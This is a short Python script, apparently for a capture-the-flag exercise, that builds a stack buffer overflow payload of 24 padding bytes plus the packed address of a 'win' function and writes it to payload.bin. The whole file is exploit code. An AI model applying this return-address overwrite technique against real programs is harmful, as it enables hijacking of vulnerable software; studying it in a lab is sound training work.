# gen.py
import struct
win = 0x0000000000401156
payload = b'A' * 24 + struct.pack('<Q', win)
open('payload.bin', 'wb').write(payload)
